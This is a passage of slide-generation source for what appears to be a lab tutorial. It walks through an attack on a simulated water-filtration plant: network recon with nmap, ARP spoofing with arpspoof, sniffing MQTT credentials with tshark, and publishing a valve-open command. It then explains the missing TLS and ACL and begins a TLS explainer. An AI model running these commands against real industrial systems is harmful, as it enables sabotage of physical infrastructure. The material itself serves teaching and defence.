<p class="note">The <span class="mono">/16</span> is the whole Docker bridge, 65k possible addresses. But every container sits in the low <span class="mono">172.18.0.x</span> range, so we sweep only the local <span class="mono">172.18.0.0/24</span>, 256 addresses, and the scan stays fast.</p>
<p class="note" style="font-size:21px;margin-top:18px">New to CIDR masks? A subnet calculator spells out the address range and host count behind any prefix like <span class="mono">/16</span> or <span class="mono">/24</span>: <a href="https://jodies.de/ipcalc/" class="mono" style="color:inherit;text-decoration:underline">jodies.de/ipcalc</a>.</p>''',
ref="attacker/scripts/01-recon.sh", page=5)

# ---- 5a Recon: scan the segment ----
slide('''<div class="kicker">Phase 1 &middot; Recon</div><h1>Scan the segment.</h1>
<p class="lead"><span class="mono">nmap</span> is the standard network scanner: it discovers which hosts are up and what each one is running.</p>
<div class="code">nmap -sn 172.18.0.0/24</div>
<div class="box code sm">Nmap scan report for 172.18.0.1<br>
Nmap scan report for 172.18.0.2<br>
Nmap scan report for 172.18.0.3<br>
Nmap scan report for 172.18.0.4<br>
Nmap scan report for 172.18.0.5</div>
<p class="note"><span class="mono">-sn</span> is chosen because it is <span class="bd">stealthy</span>: it only pings for live hosts and <span class="hl">scans no ports</span>, so it barely shows up in the logs or to an intrusion-detection system. The attacker maps the network unnoticed.</p>
<p class="note">Five hosts answer, but a ping sweep only shows who is alive, not what they are. One of them is the broker; the next command finds out which.</p>''',
ref="attacker/scripts/01-recon.sh", page=5)

# ---- 5b Identify: fingerprint the broker ----
slide('''<div class="kicker">Phase 2 &middot; Identify</div><h1>Fingerprint the broker.</h1>
<p class="lead">We already have the five live hosts, so we do not rescan the network, we just check port <span class="mono">1883</span> on those five. That is where MQTT lives.</p>
<div class="code">nmap -sV -p 1883 172.18.0.1-5</div>
<div class="box code sm">Nmap scan report for 172.18.0.2<br>
1883/tcp open  <span class="hl">mqtt</span><br>
<span class="mut">172.18.0.1, .3, .4, .5: 1883/tcp closed</span></div>
<p class="note">One port on five known hosts is a handful of packets, not a loud full-range scan, so it stays nearly as quiet as the sweep before it.</p>
<p class="note"><span class="mono">-sV</span> asks the port what it is; it answers <span class="bd">MQTT</span>. Only <span class="mono">172.18.0.2</span> has it open, so that host is <span class="hl">the broker</span>.</p>''',
ref="attacker/scripts/01-recon.sh", page=5)

# ---- 5c Identify: the broker wants a password ----
slide('''<div class="kicker">Phase 2 &middot; Identify</div><h1>Knock on the door.</h1>
<p class="lead"><span class="bd">Mosquitto</span> is the open-source MQTT broker running on that host. It ships two clients: <span class="mono">mosquitto_sub</span> to listen, <span class="mono">mosquitto_pub</span> to send. We point the listener at the broker and try to read from it.</p>
<div class="code">mosquitto_sub -h 172.18.0.2 -t '#'</div>
<div class="box code sm"><span class="rd">Connection Refused: not authorised</span></div>
<p class="note"><span class="mono">-h</span> is the broker’s address; <span class="mono">-t '#'</span> subscribes to <span class="bd">every</span> topic at once; <span class="mono">#</span> is the MQTT wildcard for “everything”.</p>
<p class="note">The broker refuses: it wants <span class="hl">a username and password</span>. We have none yet. The next phase reads one straight off the wire.</p>''',
ref="attacker/scripts/01-recon.sh", page=5)

# ---- 7 Phase 3 MITM ----
slide('''<div class="kicker">Phase 3 &middot; Sniff</div><h1>Become the man in the middle.</h1>
<p class="lead">You cannot just listen on a switched network: packets only reach the two machines that are talking. So the attacker makes them talk <span class="bd">through</span> Kali, by lying about MAC addresses (<span class="hl">ARP spoofing</span>).</p>
<svg viewBox="0 0 1000 360" xmlns="http://www.w3.org/2000/svg" style="display:block;width:100%;max-width:780px;height:auto;margin:10px auto 4px" font-family="Plex Sans,Arial"><defs><marker id="ahd" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="11" markerHeight="11" markerUnits="userSpaceOnUse" orient="auto-start-reverse"><path d="M0 1 L9 5 L0 9 Z" fill="#1A1A1A"/></marker><marker id="ahr" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="11" markerHeight="11" markerUnits="userSpaceOnUse" orient="auto-start-reverse"><path d="M0 1 L9 5 L0 9 Z" fill="#B3121B"/></marker></defs><rect x="104" y="50" width="92" height="60" rx="6" fill="#FFFFFF" stroke="#1A1A1A" stroke-width="3"/><polyline points="116,92 134,78 150,86 168,66 184,74" fill="none" stroke="#1A1A1A" stroke-width="2.4" stroke-linecap="round" stroke-linejoin="round"/><line x1="150" y1="110" x2="150" y2="122" stroke="#1A1A1A" stroke-width="3"/><line x1="131" y1="124" x2="169" y2="124" stroke="#1A1A1A" stroke-width="3" stroke-linecap="round"/><text x="150" y="150" text-anchor="middle" font-weight="700" font-size="20" fill="#1A1A1A">ics-scada</text><text x="150" y="172" text-anchor="middle" font-size="14.5" fill="#1A1A1A">the console</text><rect x="800" y="48" width="100" height="30" rx="6" fill="#FFE066" stroke="#1A1A1A" stroke-width="3"/><circle cx="816" cy="63" r="3" fill="#1A1A1A"/><line x1="872" y1="55" x2="872" y2="71" stroke="#1A1A1A" stroke-width="2.4" stroke-linecap="round"/><line x1="880" y1="55" x2="880" y2="71" stroke="#1A1A1A" stroke-width="2.4" stroke-linecap="round"/><line x1="888" y1="55" x2="888" y2="71" stroke="#1A1A1A" stroke-width="2.4" stroke-linecap="round"/><rect x="800" y="84" width="100" height="30" rx="6" fill="#FFE066" stroke="#1A1A1A" stroke-width="3"/><circle cx="816" cy="99" r="3" fill="#1A1A1A"/><line x1="872" y1="91" x2="872" y2="107" stroke="#1A1A1A" stroke-width="2.4" stroke-linecap="round"/><line x1="880" y1="91" x2="880" y2="107" stroke="#1A1A1A" stroke-width="2.4" stroke-linecap="round"/><line x1="888" y1="91" x2="888" y2="107" stroke="#1A1A1A" stroke-width="2.4" stroke-linecap="round"/><text x="850" y="150" text-anchor="middle" font-weight="700" font-size="20" fill="#1A1A1A">ics-broker</text><text x="850" y="172" text-anchor="middle" font-size="14.5" fill="#1A1A1A">the broker</text><text x="500" y="46" text-anchor="middle" font-size="16" fill="#8a8678">the link each side believes in</text><line x1="200" y1="80" x2="796" y2="80" stroke="#1A1A1A" stroke-width="3" marker-start="url(#ahd)" marker-end="url(#ahd)"/><text x="500" y="192" text-anchor="middle" font-size="16" fill="#B3121B">where the traffic really goes</text><line x1="208" y1="138" x2="452" y2="232" stroke="#B3121B" stroke-width="3" marker-start="url(#ahr)" marker-end="url(#ahr)"/><line x1="792" y1="138" x2="548" y2="232" stroke="#B3121B" stroke-width="3" marker-start="url(#ahr)" marker-end="url(#ahr)"/><path d="M450 322 C450 290 472 276 500 276 C528 276 550 290 550 322 Z" fill="#232a3d"/><circle cx="500" cy="252" r="24" fill="#232a3d"/><ellipse cx="500" cy="234" rx="45" ry="8" fill="#232a3d"/><path d="M472 234 Q472 201 500 201 Q528 201 528 234 Z" fill="#232a3d"/><rect x="482" y="247" width="15" height="11" rx="4" fill="#F7F5EF"/><rect x="503" y="247" width="15" height="11" rx="4" fill="#F7F5EF"/><text x="500" y="350" text-anchor="middle" font-weight="700" font-size="18" fill="#B3121B">ics-attacker &#183; the man in the middle</text></svg>
<p class="note" style="margin-top:34px">Kali tells the broker “the console is at my MAC” and the console “the broker is at my MAC”, so both send to Kali, which reads each packet and forwards it on. Neither side notices.</p>''',
ref="attacker/scripts/02-sniff.sh", page=7)

# ---- 7a What is ARP spoofing ----
slide('''<div class="kicker">Phase 3 &middot; Sniff</div><h1>What is ARP spoofing?</h1>
<p class="lead">Every machine has <span class="bd">two</span> addresses: an <span class="bd">IP</span> (<span class="mono">172.18.0.2</span>, the name you reach it by) and a <span class="bd">MAC</span> (burned into its network card, where data is actually delivered). On the local network delivery goes by MAC, so to reach the broker the console must first find the MAC behind that IP: it asks everyone “who has 172.18.0.2?”, the broker answers with its MAC, and the console notes the pair in its <span class="bd">ARP table</span>.</p>
<div style="display:flex;gap:40px;align-items:flex-start;margin-top:10px">
<div><div class="mono mut" style="margin-bottom:7px;font-size:15px">ics-scada ARP table &#8201; <span style="color:#0B6B2E;font-weight:700">before</span></div><table style="border-collapse:collapse;font-family:'Plex Mono',monospace;font-size:14.5px"><tr><th style="border:1px solid #D9D4C7;padding:5px 12px;text-align:left;background:#EFE9DC;font-weight:600">Address</th><th style="border:1px solid #D9D4C7;padding:5px 12px;text-align:left;background:#EFE9DC;font-weight:600">HWaddress</th><th style="border:1px solid #D9D4C7;padding:5px 12px;text-align:left;background:#EFE9DC;font-weight:600">Host</th></tr><tr><td style="border:1px solid #D9D4C7;padding:5px 12px;text-align:left;">172.18.0.1</td><td style="border:1px solid #D9D4C7;padding:5px 12px;text-align:left;">02:42:ac:12:00:01</td><td style="border:1px solid #D9D4C7;padding:5px 12px;text-align:left;"><span style="color:#9A9A95;white-space:nowrap">gateway</span></td></tr><tr><td style="border:1px solid #D9D4C7;padding:5px 12px;text-align:left;">172.18.0.2</td><td style="border:1px solid #D9D4C7;padding:5px 12px;text-align:left;">02:42:ac:12:00:02</td><td style="border:1px solid #D9D4C7;padding:5px 12px;text-align:left;"><span style="color:#9A9A95;white-space:nowrap">broker</span></td></tr><tr><td style="border:1px solid #D9D4C7;padding:5px 12px;text-align:left;">172.18.0.5</td><td style="border:1px solid #D9D4C7;padding:5px 12px;text-align:left;">02:42:ac:12:00:05</td><td style="border:1px solid #D9D4C7;padding:5px 12px;text-align:left;"><span style="color:#9A9A95;white-space:nowrap">Kali</span></td></tr></table></div>
<div><div class="mono mut" style="margin-bottom:7px;font-size:15px">ics-scada ARP table &#8201; <span class="rd" style="font-weight:700">after the spoof</span></div><table style="border-collapse:collapse;font-family:'Plex Mono',monospace;font-size:14.5px"><tr><th style="border:1px solid #D9D4C7;padding:5px 12px;text-align:left;background:#EFE9DC;font-weight:600">Address</th><th style="border:1px solid #D9D4C7;padding:5px 12px;text-align:left;background:#EFE9DC;font-weight:600">HWaddress</th><th style="border:1px solid #D9D4C7;padding:5px 12px;text-align:left;background:#EFE9DC;font-weight:600">Host</th></tr><tr><td style="border:1px solid #D9D4C7;padding:5px 12px;text-align:left;">172.18.0.1</td><td style="border:1px solid #D9D4C7;padding:5px 12px;text-align:left;">02:42:ac:12:00:01</td><td style="border:1px solid #D9D4C7;padding:5px 12px;text-align:left;"><span style="color:#9A9A95;white-space:nowrap">gateway</span></td></tr><tr><td style="border:1px solid #D9D4C7;padding:5px 12px;text-align:left;">172.18.0.2</td><td style="border:1px solid #D9D4C7;padding:5px 12px;text-align:left;background:#FFE066"><span class="rd" style="font-weight:700">02:42:ac:12:00:05</span></td><td style="border:1px solid #D9D4C7;padding:5px 12px;text-align:left;"><span style="color:#9A9A95;white-space:nowrap">broker</span></td></tr><tr><td style="border:1px solid #D9D4C7;padding:5px 12px;text-align:left;">172.18.0.5</td><td style="border:1px solid #D9D4C7;padding:5px 12px;text-align:left;">02:42:ac:12:00:05</td><td style="border:1px solid #D9D4C7;padding:5px 12px;text-align:left;"><span style="color:#9A9A95;white-space:nowrap">Kali</span></td></tr></table></div>
</div>''',
ref="attacker/scripts/02-sniff.sh", page=5)

# ---- 7b ARP spoofing commands ----
slide('''<div class="kicker">Phase 3 &middot; Sniff</div><h1>Poison both sides at once.</h1>
<p class="lead">It takes one lie in each direction, so <span class="mono">arpspoof</span> runs twice: it tells the console that Kali is the broker, and the broker that Kali is the console.</p>
<div class="code sm">arpspoof -i eth0 -t <span class="hl">&lt;console&gt;</span> <span class="hl">&lt;broker&gt;</span> &gt;/dev/null 2&gt;&amp;1 &amp;<br>
arpspoof -i eth0 -t <span class="hl">&lt;broker&gt;</span> <span class="hl">&lt;console&gt;</span> &gt;/dev/null 2&gt;&amp;1 &amp;</div>
<div class="keyrow"><div class="chip">-t</div><div class="t">the victim to poison; the second address is who Kali pretends to be <span class="bd">to that victim</span>.</div></div>
<div style="display:flex;gap:46px;align-items:flex-start;margin-top:12px">
<div><div class="mono mut" style="margin-bottom:6px;font-size:14px">ics-scada ARP table &#8201; <span class="rd" style="font-weight:700">after</span></div><table style="border-collapse:collapse;font-family:'Plex Mono',monospace;font-size:13.5px"><tr><th style="border:1px solid #D9D4C7;padding:4px 11px;text-align:left;background:#EFE9DC;font-weight:600">Address</th><th style="border:1px solid #D9D4C7;padding:4px 11px;text-align:left;background:#EFE9DC;font-weight:600">HWaddress</th><th style="border:1px solid #D9D4C7;padding:4px 11px;text-align:left;background:#EFE9DC;font-weight:600">Host</th></tr><tr><td style="border:1px solid #D9D4C7;padding:4px 11px;text-align:left;">172.18.0.1</td><td style="border:1px solid #D9D4C7;padding:4px 11px;text-align:left;">02:42:ac:12:00:01</td><td style="border:1px solid #D9D4C7;padding:4px 11px;text-align:left;"><span style="color:#9A9A95;white-space:nowrap">gateway</span></td></tr><tr><td style="border:1px solid #D9D4C7;padding:4px 11px;text-align:left;">172.18.0.2</td><td style="border:1px solid #D9D4C7;padding:4px 11px;text-align:left;background:#FFE066"><span class="rd" style="font-weight:700">02:42:ac:12:00:05</span></td><td style="border:1px solid #D9D4C7;padding:4px 11px;text-align:left;"><span style="color:#9A9A95;white-space:nowrap">broker</span></td></tr><tr><td style="border:1px solid #D9D4C7;padding:4px 11px;text-align:left;">172.18.0.5</td><td style="border:1px solid #D9D4C7;padding:4px 11px;text-align:left;">02:42:ac:12:00:05</td><td style="border:1px solid #D9D4C7;padding:4px 11px;text-align:left;"><span style="color:#9A9A95;white-space:nowrap">Kali</span></td></tr></table></div>
<div><div class="mono mut" style="margin-bottom:6px;font-size:14px">ics-broker ARP table &#8201; <span class="rd" style="font-weight:700">after</span></div><table style="border-collapse:collapse;font-family:'Plex Mono',monospace;font-size:13.5px"><tr><th style="border:1px solid #D9D4C7;padding:4px 11px;text-align:left;background:#EFE9DC;font-weight:600">Address</th><th style="border:1px solid #D9D4C7;padding:4px 11px;text-align:left;background:#EFE9DC;font-weight:600">HWaddress</th><th style="border:1px solid #D9D4C7;padding:4px 11px;text-align:left;background:#EFE9DC;font-weight:600">Host</th></tr><tr><td style="border:1px solid #D9D4C7;padding:4px 11px;text-align:left;">172.18.0.1</td><td style="border:1px solid #D9D4C7;padding:4px 11px;text-align:left;">02:42:ac:12:00:01</td><td style="border:1px solid #D9D4C7;padding:4px 11px;text-align:left;"><span style="color:#9A9A95;white-space:nowrap">gateway</span></td></tr><tr><td style="border:1px solid #D9D4C7;padding:4px 11px;text-align:left;">172.18.0.4</td><td style="border:1px solid #D9D4C7;padding:4px 11px;text-align:left;background:#FFE066"><span class="rd" style="font-weight:700">02:42:ac:12:00:05</span></td><td style="border:1px solid #D9D4C7;padding:4px 11px;text-align:left;"><span style="color:#9A9A95;white-space:nowrap">console</span></td></tr><tr><td style="border:1px solid #D9D4C7;padding:4px 11px;text-align:left;">172.18.0.5</td><td style="border:1px solid #D9D4C7;padding:4px 11px;text-align:left;">02:42:ac:12:00:05</td><td style="border:1px solid #D9D4C7;padding:4px 11px;text-align:left;"><span style="color:#9A9A95;white-space:nowrap">Kali</span></td></tr></table></div>
</div>''',
ref="attacker/scripts/02-sniff.sh", page=7)

# ---- 6b The CONNECT carries the login (plain text) ----
slide('''<div class="kicker">Phase 3 &middot; Sniff</div><h1>MQTT on port 1883 is plain text.</h1>
<p class="lead">Now we sit on the wire. What are we listening for?<br>Every MQTT client opens with a <span class="bd">CONNECT</span> packet, and the <span class="hl">username</span> and <span class="hl">password</span> ride inside it. On plain port 1883 there is no TLS to hide them.</p>
<div class="box code sm">MQ Telemetry Transport, Connect Command<br>
&nbsp;&nbsp;Client ID: scada_console<br>
&nbsp;&nbsp;User Name: <span class="mono">●●●●●●●●●●</span><br>
&nbsp;&nbsp;Password: <span class="mono">●●●●●●●●●●●●●●●●●●</span></div>
<div class="gloss"><span class="deftag"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M12 6.8C10.4 5.6 8.3 5 6 5c-1 0-2 .1-3 .3v12.5c1-.2 2-.3 3-.3 2.3 0 4.4.6 6 1.8 1.6-1.2 3.7-1.8 6-1.8 1 0 2 .1 3 .3V5.3C20 5.1 19 5 18 5c-2.3 0-4.4.6-6 1.8Z"/><path d="M12 6.8V19"/></svg>Glossary</span><div class="terms"><div><span class="dfn">TLS</span>: Transport Layer Security, the encryption behind HTTPS that scrambles a session end to end. Plain port 1883 has none of it.</div></div></div>
<p class="note" style="font-size:21px;margin-top:18px">Want the <span class="bd">CONNECT</span> packet field by field? HiveMQ's MQTT Essentials walks through it: <a href="https://www.hivemq.com/blog/mqtt-essentials-part-3-client-broker-connection-establishment/" class="mono" style="color:inherit;text-decoration:underline">hivemq.com/mqtt-essentials</a>.</p>''',
ref="broker/vulnerable/mosquitto.conf", page=6)

# ---- 8 Phase 3 read the password ----
slide('''<div class="kicker">Phase 3 &middot; Sniff</div><h1>Read the password out of the traffic.</h1>
<div class="code sm">tshark -i eth0 -f "tcp port 1883" -Y mqtt \\<br>
&nbsp;&nbsp;-T fields -e ip.src -e mqtt.msgtype -e mqtt.username -e mqtt.passwd</div>
<div class="box code sm">172.18.0.4 &nbsp; <span class="bd">1</span> &nbsp; <span class="hl">scada_user</span> &nbsp; <span class="hl">secure_scada_2024!</span><br>
172.18.0.4 &nbsp; 3 &nbsp; <span class="mut">ibis/water_filtration/commands/valve/inlet</span><br>
172.18.0.4 &nbsp; 3 &nbsp; <span class="mut">ibis/water_filtration/commands/pump/1</span></div>
<p class="note"><span class="mono">-i eth0</span>: which interface to capture on<br><span class="mono">-f "tcp port 1883"</span>: grab only that port<br><span class="mono">-Y mqtt</span>: keep only MQTT<br><span class="mono">-T fields -e …</span>: print just the named columns</p>
<div class="gloss"><span class="deftag"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M12 6.8C10.4 5.6 8.3 5 6 5c-1 0-2 .1-3 .3v12.5c1-.2 2-.3 3-.3 2.3 0 4.4.6 6 1.8 1.6-1.2 3.7-1.8 6-1.8 1 0 2 .1 3 .3V5.3C20 5.1 19 5 18 5c-2.3 0-4.4.6-6 1.8Z"/><path d="M12 6.8V19"/></svg>Glossary</span><div class="terms"><div><span class="dfn">tshark</span>: Wireshark's command-line twin; captures and dissects packets in the terminal.</div>
<div><span class="dfn">CONNECT</span> (message type 1): opens a session and carries the login.</div>
<div><span class="dfn">PUBLISH</span> (message type 3): a message sent to a topic; here, commands streaming past in the clear.</div></div></div>''',
ref="attacker/scripts/02-sniff.sh", page=8)

# ---- 9 Phase 4 enumerate ----
slide('''<div class="kicker">Phase 4 &middot; Enumerate</div><h1>Enumerate with the stolen password.</h1>
<div class="code sm">mosquitto_sub -h 172.18.0.2 -t '#' -v <span class="hl">-u scada_user -P 'secure_scada_2024!'</span></div>
<div class="box code sm">ibis/water_filtration/components/inlet_valve/state 0<br>
ibis/water_filtration/components/pump_1/state 1<br>
ibis/water_filtration/water/blending_tank/level 40.0<br>
ibis/water_filtration/water/filtered_tank/purity 99.5<br>
<span class="hl">ibis/water_filtration/commands/valve/inlet</span><br>
<span class="mut">... every component, every state, every command topic</span></div>
<p class="note">The broker has no ACL, so one valid password can read and command the entire plant.</p>
<div class="gloss"><span class="deftag"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M12 6.8C10.4 5.6 8.3 5 6 5c-1 0-2 .1-3 .3v12.5c1-.2 2-.3 3-.3 2.3 0 4.4.6 6 1.8 1.6-1.2 3.7-1.8 6-1.8 1 0 2 .1 3 .3V5.3C20 5.1 19 5 18 5c-2.3 0-4.4.6-6 1.8Z"/><path d="M12 6.8V19"/></svg>Glossary</span><div class="terms"><div><span class="dfn">ACL</span>: Access Control List, rules on who may read or write which topics.</div>
<div><span class="dfn">Enumerate</span>: to list out everything that is there; subscribing to <span class="mono">#</span> (a wildcard for every topic) walks the whole tree at once.</div></div></div>''',
ref="attacker/scripts/03-open-the-valve.sh", page=9)

# ---- 10 Phase 5 inject ----
slide('''<div class="kicker">Phase 5 &middot; Attack</div><h1>Open the valve.</h1>
<div class="code sm">mosquitto_pub -h 172.18.0.2 -u scada_user -P 'secure_scada_2024!' \\<br>
&nbsp;&nbsp;-t <span class="hl">ibis/water_filtration/commands/valve/inlet</span> -m <span class="hl">1</span></div>
<div class="code sm" style="margin-top:22px"><span class="mut">inlet_valve state before:</span> 0 &nbsp;&nbsp;<span class="arrow">&rarr;</span>&nbsp;&nbsp; <span class="mut">after:</span> <span class="rd bd">1</span></div>
<div class="box code sm" style="margin-top:20px"><span class="mut">ics-plant log:</span><br>
plant <span class="rd bd">COMMAND RECEIVED inlet-valve -&gt; open</span> &nbsp;(from .../commands/valve/inlet)</div>
<p class="note">A read-only console's stolen password just <span class="hl">moved a physical actuator</span>.</p>''',
ref="attacker/scripts/03-open-the-valve.sh", page=10)

# ---- 11 what happened ----
slide('''<h1>What just happened.</h1>
<p class="lead">An attacker who began with nothing but a position on the network:</p>
<ul class="blist">
<li>read a valid password out of a single packet,</li>
<li>listed the whole plant with it,</li>
<li>and sent a command the plant obeyed: the tank fills and the water purity falls.</li>
</ul>
<p class="note" style="margin-top:24px">No bug in the plant was exploited. The attacker only read what was on the wire, then sent a <span class="hl">normal command</span> with a real password.</p>''',
ref="docs/writeups/03-unencrypted-mqtt.md", page=11)

# ---- 12 why it works ----
slide('''<h1>Two weaknesses make the attack work.</h1>
<div class="keyrow"><div class="chip" style="min-width:230px">no encryption</div><div class="t">Port 1883 is plain TCP. MQTT puts the username and password inside the CONNECT packet as clear-text strings. Anyone who can see the traffic can read them straight off.</div></div>
<div class="keyrow"><div class="chip" style="min-width:230px">no ACL</div><div class="t"><span class="hl">Authentication is not authorization.</span> Any valid credential may publish to any topic, commands included. Even the plant&rsquo;s own password could send commands.</div></div>''',
ref="broker/vulnerable/mosquitto.conf", page=12)

# ---- 12a1 what is TLS (for newcomers) ----
TLS_FIG = '''<svg viewBox="0 0 1040 348" xmlns="http://www.w3.org/2000/svg" style="display:block;width:100%;max-width:1000px;height:auto;margin:18px auto 4px" font-family="Plex Sans,Arial">
<defs><marker id="tci" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="10" markerHeight="10" markerUnits="userSpaceOnUse" orient="auto"><path d="M0 1 L9 5 L0 9 Z" fill="#1A1A1A"/></marker><marker id="tcs" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="10" markerHeight="10" markerUnits="userSpaceOnUse" orient="auto-start-reverse"><path d="M0 1 L9 5 L0 9 Z" fill="#1A1A1A"/></marker><marker id="tcg" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="10" markerHeight="10" markerUnits="userSpaceOnUse" orient="auto"><path d="M0 1 L9 5 L0 9 Z" fill="#0B6B2E"/></marker></defs>
<text x="520" y="22" text-anchor="middle" font-size="17" font-weight="700" fill="#1A1A1A">CA</text>
<circle cx="520" cy="52" r="20" fill="#FFFFFF" stroke="#0B6B2E" stroke-width="3"/><circle cx="520" cy="52" r="11" fill="none" stroke="#0B6B2E" stroke-width="1.8"/><path d="M513 52 l5 5 l10 -12" fill="none" stroke="#0B6B2E" stroke-width="2.8" stroke-linecap="round" stroke-linejoin="round"/><polygon points="510,70 530,70 528,90 520,82 512,90" fill="#FFFFFF" stroke="#0B6B2E" stroke-width="2" stroke-linejoin="round"/>
<text x="520" y="108" text-anchor="middle" font-family="Plex Mono,monospace" font-size="12.5" fill="#1A1A1A">ca.key &#183; ca.crt</text>
<line x1="550" y1="82" x2="820.7" y2="177.3" stroke="#1A1A1A" stroke-width="2.4" marker-end="url(#tci)"/><text x="690" y="117" text-anchor="middle" font-size="14.5" fill="#1A1A1A" transform="rotate(19.4 690 117)">signs <tspan font-family="Plex Mono,monospace">server.crt</tspan> with <tspan font-family="Plex Mono,monospace">ca.key</tspan></text>
<line x1="490" y1="82" x2="217.2" y2="177.4" stroke="#1A1A1A" stroke-width="2.4" marker-end="url(#tci)"/><text x="350" y="118" text-anchor="middle" font-size="14.5" fill="#1A1A1A" transform="rotate(-19.3 350 118)">gives the client <tspan font-family="Plex Mono,monospace">ca.crt</tspan></text>
<rect x="834" y="182" width="112" height="32" rx="6" fill="#FFE066" stroke="#1A1A1A" stroke-width="3"/><circle cx="851" cy="198" r="3.4" fill="#1A1A1A"/><line x1="905" y1="189" x2="905" y2="207" stroke="#1A1A1A" stroke-width="2.4" stroke-linecap="round"/><line x1="913" y1="189" x2="913" y2="207" stroke="#1A1A1A" stroke-width="2.4" stroke-linecap="round"/><line x1="921" y1="189" x2="921" y2="207" stroke="#1A1A1A" stroke-width="2.4" stroke-linecap="round"/>
<rect x="834" y="218" width="112" height="32" rx="6" fill="#FFE066" stroke="#1A1A1A" stroke-width="3"/><circle cx="851" cy="234" r="3.4" fill="#1A1A1A"/><line x1="905" y1="225" x2="905" y2="243" stroke="#1A1A1A" stroke-width="2.4" stroke-linecap="round"/><line x1="913" y1="225" x2="913" y2="243" stroke="#1A1A1A" stroke-width="2.4" stroke-linecap="round"/><line x1="921" y1="225" x2="921" y2="243" stroke="#1A1A1A" stroke-width="2.4" stroke-linecap="round"/>
<rect x="834" y="254" width="112" height="32" rx="6" fill="#FFE066" stroke="#1A1A1A" stroke-width="3"/><circle cx="851" cy="270" r="3.4" fill="#1A1A1A"/><line x1="905" y1="261" x2="905" y2="279" stroke="#1A1A1A" stroke-width="2.4" stroke-linecap="round"/><line x1="913" y1="261" x2="913" y2="279" stroke="#1A1A1A" stroke-width="2.4" stroke-linecap="round"/><line x1="921" y1="261" x2="921" y2="279" stroke="#1A1A1A" stroke-width="2.4" stroke-linecap="round"/>
<text x="890" y="318" text-anchor="middle" font-size="17" fill="#1A1A1A">broker &#183; 8883</text><text x="890" y="340" text-anchor="middle" font-family="Plex Mono,monospace" font-size="13" fill="#1A1A1A">server.crt + server.key</text>
<rect x="96" y="182" width="108" height="96" rx="6" fill="#FFFFFF" stroke="#1A1A1A" stroke-width="3"/>
<polyline points="110,252 128,232 144,244 162,212 182,226" fill="none" stroke="#1A1A1A" stroke-width="2.4" stroke-linecap="round" stroke-linejoin="round"/>
<line x1="150" y1="278" x2="150" y2="288" stroke="#1A1A1A" stroke-width="3"/><line x1="131" y1="290" x2="169" y2="290" stroke="#1A1A1A" stroke-width="3" stroke-linecap="round"/>
<text x="150" y="318" text-anchor="middle" font-size="17" fill="#1A1A1A">console / client</text><text x="150" y="340" text-anchor="middle" font-family="Plex Mono,monospace" font-size="13" fill="#1A1A1A">holds ca.crt</text>
<text x="519" y="194" text-anchor="middle" font-size="15" fill="#1A1A1A">1 &#183; agree on a shared key<tspan font-weight="700" fill="#B3121B">*</tspan> (asymmetric); everything after this is encrypted</text>
<line x1="212" y1="206" x2="826" y2="206" stroke="#1A1A1A" stroke-width="2.6" marker-start="url(#tcs)" marker-end="url(#tci)"/>
<text x="519" y="238" text-anchor="middle" font-size="15" fill="#1A1A1A">2 &#183; shows <tspan font-family="Plex Mono,monospace" font-weight="700">server.crt</tspan> + proves it holds <tspan font-family="Plex Mono,monospace" font-weight="700">server.key</tspan> (server authentication)</text>
<line x1="826" y1="250" x2="212" y2="250" stroke="#1A1A1A" stroke-width="2.6" marker-end="url(#tci)"/>
<line x1="212" y1="276" x2="826" y2="276" stroke="#0B6B2E" stroke-width="2.8" marker-end="url(#tcg)"/>
<rect x="491" y="264" width="56" height="24" rx="5" fill="#F7F5EF"/><rect x="511" y="270" width="16" height="12" rx="2.2" fill="#0B6B2E"/><path d="M514 270 V266 a5 5 0 0 1 10 0 V270" fill="none" stroke="#0B6B2E" stroke-width="2.2"/><circle cx="519" cy="277" r="1.4" fill="#fff"/>
<text x="519" y="304" text-anchor="middle" font-size="14" fill="#0B6B2E">3 &#183; login + messages, symmetric encryption &#8594; <tspan font-weight="700">the password can&rsquo;t be read</tspan> (confidentiality)</text></svg>'''
slide(f'''<h1>First, what is TLS?</h1>
<p class="lead"><span class="bd">Transport Layer Security</span> (here TLS 1.3) encrypts the MQTT session on port <span class="mono">8883</span>, so the login and every message can no longer be read on the wire. The <span class="hl">broker</span> proves who it is with a certificate.</p>
{TLS_FIG}
<p class="note" style="font-size:20px;margin-top:34px"><span class="bd" style="color:#B3121B">*</span> How TLS 1.3 agrees the key: <a href="https://tls13.xargs.org/" class="mono" style="color:inherit;text-decoration:underline">tls13.xargs.org</a> &#183; official spec: <a href="https://www.rfc-editor.org/rfc/rfc8446" class="mono" style="color:inherit;text-decoration:underline">RFC 8446</a></p>''',
ref="broker/safe/mosquitto.conf", page=12)

# ---- 12a1-casign how the CA makes its signature ----
CASIGN_FIG = '''<svg viewBox="0 0 1040 276" xmlns="http://www.w3.org/2000/svg" style="display:block;width:100%;max-width:1040px;height:auto;margin:8px auto 0" font-family="Plex Sans,Arial">
<defs><marker id="cak" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="11" markerHeight="11" markerUnits="userSpaceOnUse" orient="auto"><path d="M0 1 L9 5 L0 9 Z" fill="#1A1A1A"/></marker></defs>
